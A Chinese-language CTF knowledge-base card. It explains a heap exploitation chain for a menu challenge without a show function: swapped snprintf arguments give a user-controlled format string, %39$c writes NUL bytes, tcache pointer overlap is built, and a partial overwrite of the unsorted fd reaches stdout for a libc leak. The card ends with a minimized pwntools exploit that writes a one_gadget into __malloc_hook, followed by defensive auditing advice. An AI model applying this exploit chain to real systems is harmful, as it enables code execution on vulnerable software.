---
id: ctf-pwn-snprintf-format-nul-bypass-tcache-stdout-malloc-hook
title: 无 show 堆题：snprintf 参数错位令用户输入作 format，%39$c 补零溢出造 tcache 重合指针，改 size 进 unsorted 后低 2 字节覆写 fd 指到 stdout 泄露，再打 __malloc_hook one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: snprintf-swapped-args-user-format-nul-bypass-tcache-overlap-unsorted-fd-stdout-io-leak-malloc-hook-onegadget
tags:
- pwn
- heap
- snprintf
- format-string
- tcache
- overlapping-chunk
- unsorted-bin
- stdout
- io-leak
- malloc-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1049
  verified_at: '2026-12-10T18:48:14+08:00'
  notes: 已对照原文全文与6张图核对：snprintf参数错位用户串作format、%39$c补零、tcache重合指针、size改0x141进unsorted、fd低2字节改stdout-0x10触发io leak、__malloc_hook写one_gadget均与exp一致；affected_versions原文未标注未设置
url: /docs/ctf/pwn/ctf-pwn-snprintf-format-nul-bypass-tcache-stdout-malloc-hook/
draft: false
kb_aliases:
- typo
- snprintf 参数错位堆溢出
- '%39$c 补零'
- snprintf format NUL 截断绕过
- tcache 重合指针
- unsorted fd 部分覆写 stdout
- io leak malloc_hook one_gadget
---

## 一句话结论

edit 把用户输入的 0x100 字节直接当成 `snprintf(dst, <极大长度>, 用户串, ...)` 的 format 时，payload 中直接出现的 `\x00` 会截断 format 导致溢出写不完整；用 `%39$c`（第 39 个可变参数恰为 0）在输出流中生成 NUL 而 format 本身不含 NUL，即可把含零字节的完整堆溢出数据写入堆块。本题（无 show、无 UAF）用它篡改 tcache 的 next 指针制造两个指向同一堆块的重合指针；再借重合指针把块 size 改成另一档并填满对应 tcache 后 free 进 unsorted bin，拿到 main_arena 指针，把它低 2 字节部分覆写指向 `_IO_2_1_stdout_-0x10`，两次 malloc 落到 stdout 上伪造 FILE 触发 IO leak 泄露 libc；最后 tcache 投毒 `__malloc_hook` 写 one_gadget 拿 shell。

## 原理

- **参数错位**：反编译可见调用形如 `snprintf(chunk_ptr, (size_t)"%lu", s, 8)`——第二个参数本应是 maxlen，却被传成常量字符串地址（极大值，等效不限长）；第三个参数本应是 format，却传入攻击者 `read` 到栈上的缓冲区 `s`。于是用户输入成为可控 format，写入目标是堆块，snprintf 的返回值/长度检查全部失效，形成“格式化字符串驱动的堆溢出”。
- **NUL 截断问题**：snprintf 以 NUL 判定 format 结束。堆利用 payload（改 size、写指针）必然含零字节，直接 `read` 再原样送入时，snprintf 在第一个 `\x00` 处停止，后续字节不会写出。
- **`%39$c` 补零**：`%39$c` 是位置参数格式符，把第 39 个可变参数按字符输出；该槽位值为 0 时即向输出流写入一个 NUL 字节，而 format 字符串本身不含 NUL，解析继续到攻击者末尾补的 `\x00` 终止符。这样“输出里有零字节、format 里没有零字节”，完整 payload 落盘。另外 snprintf 总会在输出末尾自动补一个 NUL，可当作稳定的单字节零写；若想写多字节连续零，则利用 edit 的第二条 `read` 路径（长度取自堆块中已被篡改的 size 字段），`read` 可原样接收 NUL。
- **无 UAF 造重合指针**：先用格式化字符串溢出改写某个已释放块（tcache 中）的 fd（next）低字节，使 tcache 链变成 `A -> B -> X`（X 为受害者）；连续两次 malloc 即让两个不同 index 的指针指向同一地址，后续经任一指针可改写另一指针名下的数据（等价 UAF 的读写效果）。
- **改 size 进 unsorted 拿 libc 指针**：原有 size 对应的 tcache 链已被破坏，不宜再用；通过重合指针把 victim 的 size 篡改为另一档（如 0x141），并修正 PREV_INUSE 位、清掉 tcache key 防 double free 检查。把该档 tcache（0x140）先填满 7 个，再 free 该块，它就绕过 tcache 进入 unsorted bin，其 fd/bk 被写入 main_arena 相关的 libc 指针。
- **部分覆写 fd 到 stdout**：unsorted 头（main_arena+96）与 `_IO_2_1_stdout_` 同在 libc、距离固定；libc 基址按页对齐，二者低 12 bit 固定。于是只需把 unsorted fd 的低 2 字节覆写成 `stdout-0x10` 对应的值（按页基址可爆破高位 4 bit，外层 `while(1)` 重试），就可把“下一个 unsorted 块”指到 stdout 结构体前方的伪块；malloc 两次即返回 `stdout-0x10`。写 `_flags=0xfbad1887`、读指针清零等伪造 FILE 字段后，任意一次菜单 `puts/printf` 的输出就会带出 stdout 写缓冲区附近的 libc 指针，读到 0x7f 结尾地址即得 libc 基址。
- **__malloc_hook 收尾**：libc 已知后，重复“重叠指针 + 改 tcache fd“流程，把 0x80 档 tcache 的 next 写成 `__malloc_hook-0x10`；两次 malloc 后落到 hook 附近，写 one_gadget（如 0xe3b01）到 `__malloc_hook`，下一次 malloc 触发拿 shell。

## 触发条件

- 菜单式堆题（add/delete/edit），无 show、无 UAF，edit 的 `snprintf` 实参与形参错位：用户缓冲区落在 format 位、长度参数失效。
- 栈上存在值为 0 的可变参数槽位，且可测出其位置参数索引（本题 `%39$c`）。
- glibc 带 tcache 且无 safe-linking（fd 可直接写/部分覆写），保留 `__malloc_hook`；无 show 时需 stdout/stderr IO leak 路径可到达。
- 部分覆写 unsorted fd 打 stdout 的 2 字节写入依赖页对齐，远程 ASLR 下需约 1/16 爆破（重组进程重试即可）。

## 利用步骤

1. 封装 `encode(p)`：`p.replace(b"\x00", b"%39$c") + b"\x00"`，使含零字节的 payload 能经 snprintf 完整写入。
2. 堆风水：先填满目标 tcache 档、布置相邻块；用 edit 的格式化字符串溢出改写已释放块的 tcache next 低字节，两次 malloc 得到 index 9 与 11 指向同一堆块的重合指针。
3. 经其中一个指针 edit，把 victim 的 size 改为 0x141 并修正 PREV_INUSE、清 tcache key；填满 0x140 tcache 后 free，使该块进入 unsorted bin，fd 处出现 main_arena 指针。
4. 用第二条 `read` 溢出路径（可带 NUL）把 unsorted fd 低 2 字节改成 `stdout-0x10` 对应值；malloc 两次取到 `stdout-0x10`，写入 `0xfbad1887` 与清零读指针，触发输出读回 libc 地址（爆破失败则重连重试）。
5. 重复重叠指针手法投毒 0x80 tcache 的 fd 为 `__malloc_hook-0x10`；malloc 两次后把 one_gadget 写到 `__malloc_hook`；再 malloc 触发。

## PoC

关键片段（最小化）：

```python
def myencode(p):
    return p.replace(b'\x00', b'%39$c') + b'\x00'

# 溢出改已释放块的 tcache next，制造 9/11 重合指针
payload = p64(0x80).ljust(0x88, b'a') + p64(0x91)
edit(8, myencode(payload), 'man')
add(12, 0x80); add(9, 0x80)

# 改 size 为 0x141 进 unsorted，再把 fd 低 2 字节指到 stdout-0x10
payload = b'a'*0x10 + p64(0x141) + p16(0x26a0 - 0x10)
edit(10, myencode(p64(0x10+8+2)), payload)
add(22, 0x130); add(21, 0x130)          # 第二次返回 stdout-0x10 伪块
payload = p64(0x10)*2 + p64(0xfbad1887) + p64(0)*3
# 触发输出后 recvuntil(b"\x7f") 计算 libc base（偏移按本题 libc）

# tcache 投毒 __malloc_hook，写 one_gadget
payload = p64(0x20) + b'a'*0x10 + p64(0x91) + p64(libc_base + libc.symbols['__malloc_hook'] - 0x10)
edit(13, myencode(payload), 'man')
add(8, 0x80); add(14, 0x80)
edit(14, myencode(p64(libc_base + 0xe3b01)), b'a'*8 + p64(libc_base + 0xe3b01))
add(16, 0x80)                            # malloc 触发 __malloc_hook
```

## 变体与关联

- 同一道题（/ typo）另有已验证路线：改 size 制造大块同时挂 tcache 与 unsorted，部分覆写指针到 `_IO_2_1_stderr_+216` 泄露，最终 tcache 投毒 `__free_hook-8` 写 `/bin/sh` + `system`；本卡为其等价变体（stdout-0x10 + `__malloc_hook` + one_gadget）。
- `%N$c` 的 N 取决于目标二进制栈布局，可在调试中枚举值为 0 的位置参数；也可用 `%c` 搭配可控参数输出指定字节。
- glibc 2.32+ 有 safe-linking、2.34+ 移除 `__malloc_hook`/`__free_hook`，该收尾需改为 FSOP（House of Apple 等）。
- 关联 [[ctf-pwn-snprintf-format-nul-bypass-tcache-overlap-freehook]]（同题的自由链路线）、[[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]（stdout 文件结构泄露 libc 通用手法）。

## 检测与防御

- 审计 snprintf/printf 族调用：绝不把用户输入放在 format 位；对照实参顺序（dest, maxlen, format, …），长度参数不得为无效值。
- 对无 show 场景也无法到达 stdout/stderr IO 操作的程序，收紧 `puts/printf` 的输出条件；启用 safe-linking 提高 tcache 投毒门槛。
- AWDP 修补思路（原文提及）：NOP 掉 snprintf 调用或调整 malloc 尺寸破坏预设堆布局，使既有 exp 失效；根治仍应按“format 参数应为 %s”修复。
